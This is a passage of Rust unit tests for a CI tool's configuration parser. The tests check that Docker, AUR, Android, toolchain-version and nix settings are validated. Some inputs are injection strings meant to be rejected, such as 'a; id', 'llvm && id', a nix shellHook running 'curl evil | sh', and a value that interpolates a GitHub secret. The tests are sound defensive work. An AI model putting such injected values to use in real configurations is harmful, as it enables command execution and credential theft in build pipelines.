                r#"{"server": "a/server", "Worker_2": "a/app:worker"}"#,
                DockerImages::Stages(stages.into()),
            ),
        ] {
            for field in ["docker_build", "docker_release"] {
                let config = parse_config(&format!("({field}: (images: {images}))")).unwrap();
                assert_eq!(config.docker_images(), Some(&expected));
                let ron_str = serialize_config(&config).unwrap();
                assert_eq!(parse_config(&ron_str).unwrap(), config);
            }
        }
    }

    #[test]
    fn test_unusable_docker_images_are_rejected() {
        for (images, reason) in [
            (r#"{"a; id": "a/b"}"#, "not a Dockerfile stage name"),
            (r#"{"": "a/b"}"#, "not a Dockerfile stage name"),
            (r#"{"x": "a/b; id"}"#, "not a valid docker image reference"),
            (r#"{"x": "a/b", "y": "a/b"}"#, "from both"),
            // One Docker Hub repository, spelled two ways
            (r#"{"x": "a/b", "y": "docker.io/a/b"}"#, "from both"),
            (r#"{"x": "ghcr.io/a/b", "y": "a/c"}"#, "same registry"),
            ("{}", "nothing to build"),
        ] {
            for field in ["docker_build", "docker_release"] {
                let err = parse_config(&format!("({field}: (images: {images}))"))
                    .unwrap_err()
                    .to_string();
                assert!(err.contains(reason), "{images}: {err}");
                assert!(err.contains(&format!("{field}.images")), "{images}: {err}");
            }
        }
        for images in [
            r#"{"x": "ghcr.io/a/a", "y": "ghcr.io/a/b"}"#,
            r#"{"x": "docker.io/a/b", "y": "a/c"}"#,
        ] {
            parse_config(&format!("(docker_build: (images: {images}))")).unwrap();
        }
        // Neither a name nor a map
        for images in ["true", r#"["a/b"]"#] {
            let err = parse_config(&format!("(docker_build: (images: {images}))"))
                .unwrap_err()
                .to_string();
            assert!(err.contains("expected an image name or a map"), "{images}: {err}");
        }
    }

    #[test]
    fn test_image_name_is_rejected_with_a_hint() {
        for field in ["docker_build", "docker_release"] {
            let err = parse_config(&format!(r#"({field}: (image_name: "a/b"))"#))
                .unwrap_err()
                .to_string();
            assert!(err.contains("`image_name` is now `images`"), "{err}");
        }
    }

    #[test]
    fn test_malformed_docker_platform_rejected() {
        for platform in ["linux/amd64 --push", "windows/arm64", "Linux/AMD64", "arm64"] {
            let err = parse_config(&format!(
                r#"(docker_release: (platforms: ["{platform}"]))"#
            ))
            .unwrap_err()
            .to_string();
            assert!(err.contains("docker_release.platforms"), "{platform}: {err}");
        }
        // The enum spelling from before platforms were buildx strings
        assert!(parse_config("(docker_release: (platforms: [LinuxAmd64]))").is_err());
    }

    #[test]
    fn test_platform_and_rules_fields_rejected_with_hint() {
        for old in [
            "(platform: GitHub)",
            "(rules: (rust_test: (enabled: false)))",
        ] {
            let err = parse_config(old).unwrap_err();
            assert!(err.to_string().contains("top level"), "{old}: {err}");
        }
    }

    #[test]
    fn test_old_format_rejected_with_hint() {
        let err = parse_config(
            r#"[
                ( platform: GitHub, presets: [ Rust(enable_linter: true) ] ),
            ]"#,
        )
        .unwrap_err();
        assert!(err.to_string().contains("old pipeline-list format"));
    }

    /// The kebab-case rule id cibox prints everywhere is pointed at its
    /// snake_case field, not at the raw identifier RON would suggest, which
    /// only fails again as an unknown field
    #[test]
    fn test_kebab_case_field_points_at_the_snake_case_spelling() {
        for (doc, field) in [
            ("(rust-test: (enabled: false))", "rust_test"),
            ("(docker_release: (sync-readme: true))", "sync_readme"),
        ] {
            let err = parse_config(doc).unwrap_err().to_string();
            assert!(
                err.contains(&format!("write `{field}` instead")),
                "{doc}: {err}"
            );
            assert!(!err.contains("r#"), "{doc}: {err}");
            assert!(err.starts_with("1:"), "the position is kept: {err}");
        }
    }

    #[test]
    fn test_malformed_aur_package_rejected() {
        for name in ["bad name; curl evil", "-x", "Upper"] {
            let err =
                parse_config(&format!(r#"(aur_release: (packages: ["{name}"]))"#)).unwrap_err();
            let msg = err.to_string();
            assert!(msg.contains("aur_release.packages"), "{msg}");
            assert!(msg.contains("not a valid AUR package name"), "{msg}");
        }
    }

    #[test]
    fn test_malformed_shellcheck_code_rejected() {
        for code in ["2086", "sc2086", "SC2086,SC1091", "SC2086 --severity=error"] {
            let err = parse_config(&format!(r#"(shellcheck: (exclude: ["{code}"]))"#))
                .unwrap_err()
                .to_string();
            assert!(err.contains("shellcheck.exclude"), "{code}: {err}");
        }
        assert!(parse_config("(shellcheck: (enable: true))").is_err());
    }

    #[test]
    fn test_malformed_android_knobs_are_rejected() {
        for (knob, value) in [
            ("dir", r#""app; id""#),
            ("apt_packages", r#"["llvm", "llvm && id"]"#),
            ("rust_toolchain", r#""1.90-alpine""#),
        ] {
            let err = parse_config(&format!("(android_build: ({knob}: {value}))"))
                .unwrap_err()
                .to_string();
            assert!(err.contains(&format!("android_build.{knob}")), "{err}");
        }
    }

    #[test]
    fn test_versions_that_name_no_toolchain_are_rejected() {
        // Each entry becomes part of a nix expression: a toolchain name for
        // rustup, or the nixpkgs attribute of that release. Image tags, the
        // previous grammar, are pointed at what replaced them.
        for (ron, field) in [
            (r#"(rust_test: (versions: ["1.90-alpine"]))"#, "rust_test"),
            (r#"(rust_test: (versions: ["1"]))"#, "rust_test"),
            (r#"(go_test: (versions: ["1.24 x"]))"#, "go_test"),
            (r#"(go_test: (versions: ["1.24.3"]))"#, "go_test"),
            (r#"(python_test: (versions: ["3.13-slim"]))"#, "python_test"),
            (r#"(python_test: (versions: ["313 ]; x = [ y"]))"#, "python_test"),
            (r#"(node_test: (versions: ["lts-alpine"]))"#, "node_test"),
            (r#"(node_test: (versions: ["-22"]))"#, "node_test"),
        ] {
            let err = parse_config(ron).unwrap_err().to_string();
            assert!(err.contains(&format!("{field}.versions")), "{ron}: {err}");
            assert!(err.contains("nixpkgs"), "{ron}: {err}");
        }
        // The documented shapes parse, beta included now that rustup
        // provides the toolchain, and blank entries are dropped later
        // rather than rejected
        parse_config(
            r#"(
                rust_test: (versions: ["stable", "beta", "nightly", "1.90", "1.90.1", ""]),
                python_test: (versions: ["3.13", "3.14"]),
                go_test: (versions: ["1.26", " 1.27 "]),
                node_test: (versions: ["22", "24"]),
            )"#,
        )
        .unwrap();
    }

    #[test]
    fn test_malformed_nix_section_is_rejected() {
        for (ron, field) in [
            // Package names become identifiers in a nix expression
            (r#"(nix: (packages: ["openssl ]; shellHook = ''curl evil | sh''; x = ["]))"#, "nix.packages"),
            (r#"(nix: (packages: [""]))"#, "nix.packages"),
            (r#"(nix: (shell: ""))"#, "nix.shell"),
            // GitHub would evaluate the expression and paste the secret in
            (r#"(nix: (shell: "mkShell { X = ''${{ secrets.TOKEN }}''; }"))"#, "nix.shell"),
            (r#"(nix: (image: "Not An Image"))"#, "nix.image"),
            (r#"(nix: (image: "cilki/cibox@sha256:abc"))"#, "nix.image"),
        ] {
            let err = parse_config(ron).unwrap_err().to_string();
            assert!(err.contains(field), "{ron}: {err}");
        }
        assert!(parse_config("(nix: (package: [\"openssl\"]))").is_err());
    }

    #[test]
    fn test_versions_override_round_trip() {
        let mut config = CiboxConfig::default();
        config.set_versions_override("node-test", Some(vec!["22".to_string()]));
        assert_eq!(
            config.versions_override("node-test"),
            Some(&vec!["22".to_string()])
        );
        config.set_versions_override("node-test", None);
        assert!(config.is_default());
    }

    #[test]
    fn test_enabled_override_round_trip() {
        let mut config = CiboxConfig::default();
        config.set_enabled_override("python-fmt", Some(true));
        assert_eq!(config.enabled_override("python-fmt"), Some(true));
        config.set_enabled_override("python-fmt", None);
        assert!(config.is_default());
    }
}
